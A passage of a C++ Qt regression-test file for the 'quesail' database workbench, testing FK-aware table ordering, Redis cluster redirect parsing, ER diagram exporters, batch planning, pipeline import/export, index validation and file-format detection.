        QCOMPARE(quesail::decodeBase64IfPrintableUtf8(QByteArrayLiteral("/+8AAA=="), &binaryOk), QString());
        QVERIFY(!binaryOk);

        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("1.234567890123456789E+18")),
                 QStringLiteral("1234567890123456789"));
        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("5e-4")),
                 QStringLiteral("0.0005"));
        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("98765432109876543210.0123456789")),
                 QStringLiteral("98765432109876543210.0123456789"));
    }
}

void WorkbenchRegressionTest::testSprintXFeatures() {
    // X1 (TablePlus#2447): FK-aware topological ordering for SQL export & drop
    {
        quesail::TableDefinition orderItems;
        orderItems.node.object = QStringLiteral("order_items");
        quesail::TableObject fkItemOrder;
        fkItemOrder.kind = quesail::TableObjectKind::ForeignKey;
        fkItemOrder.name = QStringLiteral("fk_item_order");
        fkItemOrder.referenceTable = QStringLiteral("orders");
        fkItemOrder.enabled = true;
        orderItems.objects << fkItemOrder;

        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject fkOrderUser;
        fkOrderUser.kind = quesail::TableObjectKind::ForeignKey;
        fkOrderUser.name = QStringLiteral("fk_order_user");
        fkOrderUser.referenceTable = QStringLiteral("users");
        fkOrderUser.enabled = true;
        orders.objects << fkOrderUser;

        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");

        const QVector<quesail::TableDefinition> tables{orderItems, orders, users};
        const auto order = quesail::orderTablesForSqlExport(tables);
        QVERIFY(!order.hasCycles);
        QCOMPARE(order.orderedIndices, (QVector<int>{2, 1, 0})); // users -> orders -> order_items
        QCOMPARE(order.dropOrderIndices, (QVector<int>{0, 1, 2}));
    }

    // X2 (TablePlus#1280): Redis Cluster MOVED / ASK redirect parser & bounded hop guard
    {
        const auto moved = quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 3999 127.0.0.1:6381"));
        QVERIFY(moved.isValid());
        QCOMPARE(moved.kind, quesail::RedisClusterRedirectKind::Moved);
        QCOMPARE(moved.slot, 3999);
        QCOMPARE(moved.host, QStringLiteral("127.0.0.1"));
        QCOMPARE(moved.port, 6381);

        const auto ask = quesail::parseRedisClusterRedirect(QStringLiteral("-ASK 12182 [2001:db8::1]:6382"));
        QVERIFY(ask.isValid());
        QCOMPARE(ask.kind, quesail::RedisClusterRedirectKind::Ask);
        QCOMPARE(ask.slot, 12182);
        QCOMPARE(ask.host, QStringLiteral("2001:db8::1"));
        QCOMPARE(ask.port, 6382);

        QVERIFY(quesail::shouldFollowRedisRedirect(0, 5));
        QVERIFY(quesail::shouldFollowRedisRedirect(4, 5));
        QVERIFY(!quesail::shouldFollowRedisRedirect(5, 5));
    }

    // X3 (dbeaver#20964): Schema compare object-kind and wildcard name filters
    {
        quesail::er::Project src, dst;
        quesail::TableDefinition tblOrders, tblUsers, viewOrders;
        tblOrders.node.kind = QStringLiteral("table");
        tblOrders.node.object = QStringLiteral("orders_2026");
        tblUsers.node.kind = QStringLiteral("table");
        tblUsers.node.object = QStringLiteral("users");
        viewOrders.node.kind = QStringLiteral("view");
        viewOrders.node.object = QStringLiteral("orders_summary_v");

        src.add(tblOrders);
        src.add(tblUsers);
        src.add(viewOrders);
        dst.add(tblOrders);

        quesail::SchemaCompareOptions opts;
        opts.includeViews = false;
        opts.nameFilter = QStringLiteral("ord*");
        const auto res = quesail::compareSchemaProjects(src, dst, opts);
        QCOMPARE(res.diffs.size(), 1);
        QCOMPARE(res.diffs.first().objectName, QStringLiteral("orders_2026"));
    }

    // X4 (dbeaver#6215 + Sequel-Ace#2217): ER Diagram Mermaid & Graphviz DOT exporters
    {
        quesail::er::Project proj;
        proj.title = QStringLiteral("Shop Schema");

        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableColumn uId;
        uId.name = QStringLiteral("id");
        uId.type = QStringLiteral("bigint");
        uId.primaryKey = 1;
        users.columns << uId;

        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableColumn oId;
        oId.name = QStringLiteral("id");
        oId.type = QStringLiteral("bigint");
        oId.primaryKey = 1;
        quesail::TableColumn oUid;
        oUid.name = QStringLiteral("user_id");
        oUid.type = QStringLiteral("bigint");
        orders.columns << oId << oUid;
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        fk.enabled = true;
        orders.objects << fk;

        proj.add(users);
        proj.add(orders);
        const auto graph = quesail::er::makeGraph(proj);

        const QString mermaid = quesail::er::renderErProjectMermaid(proj, graph);
        QVERIFY(mermaid.startsWith(QStringLiteral("erDiagram")));
        QVERIFY(mermaid.contains(QStringLiteral("bigint id PK")));
        QVERIFY(mermaid.contains(QStringLiteral("bigint user_id FK")));
        QVERIFY(mermaid.contains(QStringLiteral("users ||--o{ orders : \"fk_orders_user\"")));

        const QString dot = quesail::er::renderErProjectDot(proj, graph);
        QVERIFY(dot.contains(QStringLiteral("digraph \"Shop Schema\"")));
        QVERIFY(dot.contains(QStringLiteral("orders -> users [label=\"fk_orders_user\"];")));
    }

    // X5 (pgadmin4#6776): Parallel read-only multi-statement batch planner
    {
        const QString readOnlyBatch = QStringLiteral(
            "SELECT count(*) FROM users;\n"
            "SHOW TABLES;\n"
            "SELECT * FROM orders LIMIT 10;");
        const auto plan = quesail::planParallelReadOnlyBatch(quesail::DatabaseKind::MySQL, readOnlyBatch, 2);
        QVERIFY(plan.eligibleForParallel);
        QCOMPARE(plan.statements.size(), 3);
        QCOMPARE(plan.statements.first(), QStringLiteral("SELECT count(*) FROM users"));
        QCOMPARE(plan.statements.last(), QStringLiteral("SELECT * FROM orders LIMIT 10"));
        const auto utf8Plan = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT '订单;项目'; SELECT 'abc';"), 2);
        QVERIFY(utf8Plan.eligibleForParallel);
        QCOMPARE(utf8Plan.statements, QStringList({"SELECT '订单;项目'", "SELECT 'abc'"}));
        QCOMPARE(plan.recommendedWorkers, 2);
        QVERIFY(plan.fallbackReason.isEmpty());
    }

    // X6 (dbeaver#22579): Automation pipeline bundle JSON export/import round-trip
    {
        quesail::AutomationPipeline p1;
        p1.id = QStringLiteral("nightly");
        p1.name = QStringLiteral("Nightly Export");
        quesail::AutomationStep s1;
        s1.id = QStringLiteral("s1");
        s1.name = QStringLiteral("Dump Users");
        s1.connectionId = QStringLiteral("conn_prod");
        s1.sqlOrPath = QStringLiteral("SELECT * FROM users");
        p1.steps << s1;

        const QJsonObject bundle = quesail::exportAutomationPipelinesBundle({p1});
        QStringList warnings;
        const auto imported = quesail::importAutomationPipelinesBundle(bundle, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.first().id, QStringLiteral("nightly"));
        QCOMPARE(imported.first().steps.size(), 1);
        QCOMPARE(imported.first().steps.first().connectionId, QStringLiteral("conn_prod"));
        QVERIFY(warnings.isEmpty());
    }

    // X7 (Script folder binding): Longest-prefix folder inheritance & JSON round-trip
    {
        QVector<quesail::ScriptFolderBinding> bindings{
            {QStringLiteral("/work/repo"), QStringLiteral("conn_root"), QStringLiteral("app_dev"), QStringLiteral("public")},
            {QStringLiteral("/work/repo/analytics/"), QStringLiteral("conn_bi"), QStringLiteral("warehouse"), QStringLiteral("mart")}
        };
        const auto json = quesail::serializeScriptFolderBindings(bindings);
        const auto parsed = quesail::parseScriptFolderBindings(json);
        QCOMPARE(parsed.size(), 2);

        const auto biMatch = quesail::resolveScriptFolderBinding(
            QStringLiteral("/work/repo/analytics/daily/kpi.sql"), parsed);
        QVERIFY(biMatch.has_value());
        QCOMPARE(biMatch->profileId, QStringLiteral("conn_bi"));
        QCOMPARE(biMatch->database, QStringLiteral("warehouse"));

        const auto partialSibling = quesail::resolveScriptFolderBinding(
            QStringLiteral("/work/repo2/query.sql"), parsed);
        QVERIFY(!partialSibling.has_value());
    }

    // X8: Column-length clamping (byte vs code-point) & data generation ordering
    {
        quesail::TableColumn oraByteCol;
        oraByteCol.name = QStringLiteral("title");
        oraByteCol.type = QStringLiteral("VARCHAR2(6 BYTE)");
        const QString clampedOra = quesail::clampGeneratedTextForColumn(
            QStringLiteral("你好世界"), oraByteCol, quesail::DatabaseKind::Oracle);
        QCOMPARE(clampedOra, QStringLiteral("你好")); // 2 chars * 3 UTF-8 bytes = 6 bytes

        quesail::TableColumn charCol;
        charCol.name = QStringLiteral("code");
        charCol.type = QStringLiteral("VARCHAR(4)");
        QCOMPARE(quesail::clampGeneratedTextForColumn(
                     QStringLiteral("ABCDEF"), charCol, quesail::DatabaseKind::MySQL),
                 QStringLiteral("ABCD"));

        quesail::TableDefinition parentTbl, childTbl;
        parentTbl.node.object = QStringLiteral("customers");
        childTbl.node.object = QStringLiteral("invoices");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_inv_cust");
        fk.referenceTable = QStringLiteral("customers");
        fk.enabled = true;
        childTbl.objects << fk;
        QCOMPARE(quesail::orderTablesForDataGeneration({childTbl, parentTbl}),
                 (QStringList{QStringLiteral("customers"), QStringLiteral("invoices")}));

        // Coexisting case-distinct tables in the same schema must preserve exact casing & FK edges
        quesail::TableDefinition upperParent, upperChild, lowerParent, lowerChild;
        upperParent.node.schema = QStringLiteral("APP");
        upperParent.node.object = QStringLiteral("CUSTOMERS");
        lowerParent.node.schema = QStringLiteral("APP");
        lowerParent.node.object = QStringLiteral("customers");

        upperChild.node.schema = QStringLiteral("APP");
        upperChild.node.object = QStringLiteral("ORDERS");
        quesail::TableObject upperFk;
        upperFk.kind = quesail::TableObjectKind::ForeignKey;
        upperFk.name = QStringLiteral("FK_ORDERS_CUSTOMERS");
        upperFk.referenceSchema = QStringLiteral("APP");
        upperFk.referenceTable = QStringLiteral("CUSTOMERS");
        upperFk.enabled = true;
        upperChild.objects << upperFk;

        lowerChild.node.schema = QStringLiteral("APP");
        lowerChild.node.object = QStringLiteral("orders");
        quesail::TableObject lowerFk;
        lowerFk.kind = quesail::TableObjectKind::ForeignKey;
        lowerFk.name = QStringLiteral("fk_orders_customers");
        lowerFk.referenceSchema = QStringLiteral("APP");
        lowerFk.referenceTable = QStringLiteral("customers");
        lowerFk.enabled = true;
        lowerChild.objects << lowerFk;

        // Place CUSTOMERS and orders before customers so case-folding would wrongly link orders -> CUSTOMERS
        const QStringList exactOrdered = quesail::orderTablesForDataGeneration(
            {upperParent, lowerChild, lowerParent, upperChild});
        QCOMPARE(exactOrdered.size(), 4);
        QVERIFY(exactOrdered.contains(QStringLiteral("CUSTOMERS"), Qt::CaseSensitive));
        QVERIFY(exactOrdered.contains(QStringLiteral("customers"), Qt::CaseSensitive));
        QVERIFY(exactOrdered.contains(QStringLiteral("ORDERS"), Qt::CaseSensitive));
        QVERIFY(exactOrdered.contains(QStringLiteral("orders"), Qt::CaseSensitive));
        QVERIFY(exactOrdered.indexOf(QStringLiteral("CUSTOMERS")) < exactOrdered.indexOf(QStringLiteral("ORDERS")));
        QVERIFY(exactOrdered.indexOf(QStringLiteral("customers")) < exactOrdered.indexOf(QStringLiteral("orders")));

        const auto subLower = quesail::selectTablesForExport(
            {upperParent, lowerChild, lowerParent, upperChild},
            {QStringLiteral("APP.orders")}, true, false);
        QCOMPARE(subLower.orderedIndices.size(), 2);
        QCOMPARE(subLower.orderedIndices.at(0), 2); // customers
        QCOMPARE(subLower.orderedIndices.at(1), 1); // orders

        // Wave-layered CaseSensitive topological order with 12 coexisting uppercase/lowercase tables
        const auto makeTbl = [](const QString &name, const QStringList &refs = {}) {
            quesail::TableDefinition t;
            t.node.schema = QStringLiteral("TESTAAA");
            t.node.object = name;
            for (const QString &r : refs) {
                quesail::TableObject fk;
                fk.kind = quesail::TableObjectKind::ForeignKey;
                fk.name = QStringLiteral("FK_") + name + QStringLiteral("_") + r;
                fk.referenceSchema = QStringLiteral("TESTAAA");
                fk.referenceTable = r;
                fk.enabled = true;
                t.objects << fk;
            }
            return t;
        };
        const QVector<quesail::TableDefinition> twelveTables{
            makeTbl(QStringLiteral("shipments"), {QStringLiteral("orders")}),
            makeTbl(QStringLiteral("SHIPMENTS"), {QStringLiteral("ORDERS")}),
            makeTbl(QStringLiteral("order_items"), {QStringLiteral("orders"), QStringLiteral("products")}),
            makeTbl(QStringLiteral("ORDER_ITEMS"), {QStringLiteral("ORDERS"), QStringLiteral("PRODUCTS")}),
            makeTbl(QStringLiteral("products")),
            makeTbl(QStringLiteral("PRODUCTS")),
            makeTbl(QStringLiteral("orders"), {QStringLiteral("customers")}),
            makeTbl(QStringLiteral("ORDERS"), {QStringLiteral("CUSTOMERS")}),
            makeTbl(QStringLiteral("order_archive")),
            makeTbl(QStringLiteral("ORDER_ARCHIVE")),
            makeTbl(QStringLiteral("customers")),
            makeTbl(QStringLiteral("CUSTOMERS")),
        };
        QCOMPARE(quesail::orderTablesForDataGeneration(twelveTables, true),
                 (QStringList{
                     QStringLiteral("CUSTOMERS"), QStringLiteral("ORDER_ARCHIVE"), QStringLiteral("PRODUCTS"),
                     QStringLiteral("customers"), QStringLiteral("order_archive"), QStringLiteral("products"),
                     QStringLiteral("ORDERS"), QStringLiteral("orders"),
                     QStringLiteral("ORDER_ITEMS"), QStringLiteral("SHIPMENTS"),
                     QStringLiteral("order_items"), QStringLiteral("shipments"),
                 }));

        // Strict case-sensitive subset must NOT bind ORDER_ITEMS -> lowercase orders when ORDERS is absent
        const QVector<quesail::TableDefinition> omittedUpperParent{
            makeTbl(QStringLiteral("orders")),
            makeTbl(QStringLiteral("ORDER_ITEMS"), {QStringLiteral("ORDERS")}),
        };
        const auto subsetUpperOnly = quesail::selectTablesForExport(
            omittedUpperParent, {QStringLiteral("TESTAAA.ORDER_ITEMS")}, true, false, true);
        QCOMPARE(subsetUpperOnly.orderedIndices, (QVector<int>{1}));

        // Cross-case reference (lowercase orders -> uppercase ORDERS) must not be treated as self-reference
        const QVector<quesail::TableDefinition> crossCasePair{
            makeTbl(QStringLiteral("orders"), {QStringLiteral("ORDERS")}),
            makeTbl(QStringLiteral("ORDERS")),
        };
        QCOMPARE(quesail::orderTablesForDataGeneration(crossCasePair, true),
                 (QStringList{QStringLiteral("ORDERS"), QStringLiteral("orders")}));

        QVERIFY(quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::Dameng));
        QVERIFY(quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::Oracle));
        QVERIFY(quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(!quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::SQLite));
        QVERIFY(!quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::MySQL));
        QVERIFY(!quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::SQLServer));
        QVERIFY(!quesail::isCaseSensitiveTableIdentifierDriver(quesail::DatabaseKind::Unknown));
    }

    // Duplicate column extraction and validation in indexes, foreign keys, and INCLUDE columns
    {
        QCOMPARE(quesail::extractIndexKeyColumnNames(
                     QStringLiteral("`column_3`, `column_3`, `column_3`"), quesail::DatabaseKind::MySQL),
                 (QStringList{QStringLiteral("column_3"), QStringLiteral("column_3"), QStringLiteral("column_3")}));
        QCOMPARE(quesail::extractIndexKeyColumnNames(
                     QStringLiteral("`column_3`(10), `column_3` DESC"), quesail::DatabaseKind::MySQL),
                 (QStringList{QStringLiteral("column_3"), QStringLiteral("column_3")}));
        QCOMPARE(quesail::extractIndexKeyColumnNames(
                     QStringLiteral("\"col\" ASC, \"col\" DESC"), quesail::DatabaseKind::PostgreSQL),
                 (QStringList{QStringLiteral("col"), QStringLiteral("col")}));
        QVERIFY(quesail::extractIndexKeyColumnNames(
                    QStringLiteral("LOWER(email), UPPER(email)"), quesail::DatabaseKind::PostgreSQL)
                    .isEmpty());
        QCOMPARE(quesail::extractIndexKeyColumnNames(
                     QStringLiteral("a, LOWER(a)"), quesail::DatabaseKind::PostgreSQL),
                 (QStringList{QStringLiteral("a")}));

        const auto makeColumn = [](const QString& name, const QString& type, bool nullable, int pk) {
            quesail::TableColumn col;
            col.originalName = name;
            col.name = name;
            col.type = type;
            col.nullable = nullable;
            col.primaryKey = pk;
            return col;
        };

        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition before, after;
        after.exists = before.exists = true;
        after.node.kind = before.node.kind = QStringLiteral("table");
        after.node.database = before.node.database = QStringLiteral("shop");
        after.node.object = before.node.object = QStringLiteral("testaaaaa");
        const auto c1 = makeColumn(QStringLiteral("id"), QStringLiteral("INT"), false, 1);
        const auto c2 = makeColumn(QStringLiteral("column_3"), QStringLiteral("VARCHAR(64)"), true, 0);
        const auto c3 = makeColumn(QStringLiteral("email"), QStringLiteral("VARCHAR(120)"), true, 0);
        before.columns = {c1, c2, c3};
        after.columns = {c1, c2, c3};

        // MySQL rejects duplicate index columns (same name, case-insensitive, or prefix length)
        quesail::TableObject dupIdx;
        dupIdx.kind = quesail::TableObjectKind::Index;
        dupIdx.name = QStringLiteral("idx_dup");
        dupIdx.expression = QStringLiteral("`column_3`, `column_3`, `column_3`");
        after.objects = {dupIdx};
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(mysql, before, after));

        after.objects[0].expression = QStringLiteral("`column_3`, `COLUMN_3`");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(mysql, before, after));

        after.objects[0].expression = QStringLiteral("`column_3`(10), `column_3` DESC");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(mysql, before, after));

        // MySQL rejects duplicate FK local and referenced columns
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_dup");
        fk.referenceTable = QStringLiteral("parents");
        fk.columns = {QStringLiteral("id"), QStringLiteral("ID")};
        fk.referenceColumns = {QStringLiteral("p1"), QStringLiteral("p2")};
        after.objects = {fk};
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(mysql, before, after));

        fk.columns = {QStringLiteral("id"), QStringLiteral("column_3")};
        fk.referenceColumns = {QStringLiteral("p1"), QStringLiteral("P1")};
        after.objects = {fk};
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(mysql, before, after));

        // PostgreSQL: case-distinct columns allowed, exact duplicates / INCLUDE duplicates / overlap rejected
        quesail::ConnectionProfile pg;
        pg.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::TableDefinition pgBefore, pgAfter;
        pgAfter.exists = pgBefore.exists = true;
        pgAfter.node.kind = pgBefore.node.kind = QStringLiteral("table");
        pgAfter.node.schema = pgBefore.node.schema = QStringLiteral("public");
        pgAfter.node.object = pgBefore.node.object = QStringLiteral("items");
        const auto pLow = makeColumn(QStringLiteral("col"), QStringLiteral("int"), false, 1);
        const auto pUp = makeColumn(QStringLiteral("COL"), QStringLiteral("int"), true, 0);
        const auto pEmail = makeColumn(QStringLiteral("email"), QStringLiteral("text"), true, 0);
        pgBefore.columns = {pLow, pUp, pEmail};
        pgAfter.columns = {pLow, pUp, pEmail};

        quesail::TableObject pgIdx;
        pgIdx.kind = quesail::TableObjectKind::Index;
        pgIdx.name = QStringLiteral("idx_pg");
        pgIdx.expression = QStringLiteral("\"col\", \"COL\"");
        pgAfter.objects = {pgIdx};
        QVERIFY(!quesail::tableChangeSql(pg, pgBefore, pgAfter).isEmpty());

        pgAfter.objects[0].expression = QStringLiteral("LOWER(email), UPPER(email)");
        QVERIFY(!quesail::tableChangeSql(pg, pgBefore, pgAfter).isEmpty());

        pgAfter.objects[0].expression = QStringLiteral("\"col\" ASC, \"col\" DESC");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(pg, pgBefore, pgAfter));

        pgAfter.objects[0].expression = QStringLiteral("\"col\"");
        pgAfter.objects[0].constraint = true;
        pgAfter.objects[0].unique = true;
        pgAfter.objects[0].expression = QStringLiteral("\"col\", \"col\"");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(pg, pgBefore, pgAfter));

        pgAfter.objects[0].constraint = false;
        pgAfter.objects[0].expression = QStringLiteral("\"col\"");
        pgAfter.objects[0].includedColumns = {QStringLiteral("COL"), QStringLiteral("COL")};
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(pg, pgBefore, pgAfter));

        pgAfter.objects[0].includedColumns = {QStringLiteral("col")};
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(pg, pgBefore, pgAfter));

        // Dameng: rejects exact duplicate index columns, allows distinct case
        quesail::ConnectionProfile dm;
        dm.driver = quesail::DatabaseKind::Dameng;
        pgAfter.objects[0].includedColumns.clear();
        pgAfter.objects[0].expression = QStringLiteral("\"col\", \"COL\"");
        QVERIFY(!quesail::tableChangeSql(dm, pgBefore, pgAfter).isEmpty());
        pgAfter.objects[0].expression = QStringLiteral("\"COL\", \"COL\"");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::tableChangeSql(dm, pgBefore, pgAfter));
    }
}

void WorkbenchRegressionTest::testSprintXBugFixesAndRegressions() {
    // X1 regression: FK cycle detected cleanly without losing tables
    {
        quesail::TableDefinition a, b;
        a.node.object = QStringLiteral("table_a");
        b.node.object = QStringLiteral("table_b");
        quesail::TableObject fkA, fkB;
        fkA.kind = quesail::TableObjectKind::ForeignKey;
        fkA.referenceTable = QStringLiteral("table_b");
        fkA.enabled = true;
        fkB.kind = quesail::TableObjectKind::ForeignKey;
        fkB.referenceTable = QStringLiteral("table_a");
        fkB.enabled = true;
        a.objects << fkA;
        b.objects << fkB;

        const auto order = quesail::orderTablesForSqlExport({a, b});
        QVERIFY(order.hasCycles);
        QCOMPARE(order.orderedIndices.size(), 2);
        QCOMPARE(order.cycleTables.size(), 2);
    }

    // X2 regression: Reject invalid cluster redirect slots/ports and unrelated error lines
    {
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 16384 127.0.0.1:6379")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 100 127.0.0.1:0")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ASK 100 127.0.0.1:70000")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ERR syntax error")).isValid());
        QVERIFY(!quesail::shouldFollowRedisRedirect(-1, 5));
        QVERIFY(!quesail::shouldFollowRedisRedirect(5, 5));
    }

    // X5 regression: Unsafe statements force sequential fallback with reason
    {
        const auto writeBatch = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; UPDATE users SET active = false;"));
        QVERIFY(!writeBatch.eligibleForParallel);
        QCOMPARE(writeBatch.recommendedWorkers, 1);
        QVERIFY(!writeBatch.fallbackReason.isEmpty());

        const auto selectInto = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; SELECT * INTO tmp_t FROM users;"));
        QVERIFY(!selectInto.eligibleForParallel);

        const auto pragmaSet = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::SQLite,
            QStringLiteral("PRAGMA table_info('users'); PRAGMA foreign_keys = ON;"));
        QVERIFY(!pragmaSet.eligibleForParallel);
    }

    // X6 regression: Warn & ignore sensitive credential fields and duplicate step IDs on import
    {
        const QJsonObject taintedBundle{
            {QStringLiteral("formatVersion"), 1},
            {QStringLiteral("pipelines"), QJsonArray{
                QJsonObject{
                    {QStringLiteral("id"), QStringLiteral("p1")},
                    {QStringLiteral("name"), QStringLiteral("Imported")},
                    {QStringLiteral("password"), QStringLiteral("do-not-trust")},
                    {QStringLiteral("steps"), QJsonArray{
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("")}},
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("c2")}}
                    }}
                }
            }}
        };
        QStringList warnings;
        const auto imported = quesail::importAutomationPipelinesBundle(taintedBundle, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.first().steps.size(), 2);
        QCOMPARE(imported.first().steps.at(1).id, QStringLiteral("dup_2"));
        QVERIFY(warnings.size() >= 3);
    }

    // X9: Dialect-aware Copy-as-SQL literal formatting for BYTEA / VARBINARY / RAW / BIT
    {
        const QByteArray bytes = QByteArray::fromHex("deadbeef");
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("'\\xdeadbeef'::bytea"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0xdeadbeef"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::Oracle),
                 QStringLiteral("HEXTORAW('deadbeef')"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'deadbeef'"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(QByteArray::fromHex("01"), quesail::DatabaseKind::MySQL, QStringLiteral("BIT(1)")),
                 QStringLiteral("0x01"));

        QTableView grid;
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("payload")};
        qr.columnTypes = {QStringLiteral("int4"), QStringLiteral("bytea")};
        qr.rows = {{QVariant(7), QByteArray::fromHex("cafe")}};
        model.setResult(qr);
        grid.setModel(&model);
        grid.setProperty("quesailDialect", int(quesail::DatabaseKind::PostgreSQL));
        grid.setProperty("quesailTableName", QStringLiteral("events"));
        grid.selectRow(0);
        const QString sql = quesail::ui::resultSelectionSqlInsert(&grid);
        QVERIFY(sql.contains(QStringLiteral("'\\xcafe'::bytea")));
    }

    // X10 (TablePlus#3355 + #3334): Header-magic format & local database detection without extensions
    {
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("PAR1xxxx")),
                 quesail::LocalFileFormat::Parquet);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArray("\x50\x4b\x03\x04", 4)),
                 quesail::LocalFileFormat::Xlsx);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("{\"a\":1}\n{\"a\":2}\n")),
                 quesail::LocalFileFormat::Ndjson);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("[{\"a\":1}]")),
                 quesail::LocalFileFormat::Json);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("col1\tcol2\n1\t2\n")),
                 quesail::LocalFileFormat::Tsv);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString sqliteNoExt = dir.filePath(QStringLiteral("dump.dat"));
        {
            QFile f(sqliteNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("SQLite format 3\0header", 22));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(sqliteNoExt), quesail::DatabaseKind::SQLite);

        const QString duckNoExt = dir.filePath(QStringLiteral("analytics.bin"));
        {
            QFile f(duckNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("\x00\x00\x00\x00\x00\x00\x00\x00" "DUCK\x00\x00\x00\x00", 16));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(duckNoExt), quesail::DatabaseKind::DuckDb);
    }
}

void WorkbenchRegressionTest::testSprintYFeatures() {
    // Y1 (dbeaver#21600) + Y8 (dbeaver#6861): OS light/dark theme auto-sync & multi-result layout persistence
    {
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), false), quesail::ui::ThemeMode::Light);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("auto"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("dark"), false), quesail::ui::ThemeMode::Dark);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.themeMode = QStringLiteral("system");
        saved.multiResultLayout = QStringLiteral("vertical");
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QCOMPARE(loaded.themeMode, QStringLiteral("system"));
        QCOMPARE(loaded.multiResultLayout, QStringLiteral("vertical"));
    }

    // Y2 (dbeaver#9964): UUID primary-key WHERE predicate builder across dialects
    {
        quesail::TableColumn col;
        col.name = QStringLiteral("id");
        col.type = QStringLiteral("uuid");
        const QString sample = QStringLiteral("550E8400-E29B-41D4-A716-446655440000");

        QVERIFY(quesail::isUuidColumnType(col.type));
        QVERIFY(quesail::isUuidColumnType(QStringLiteral("uniqueidentifier")));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("\"id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid"));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::SQLServer),
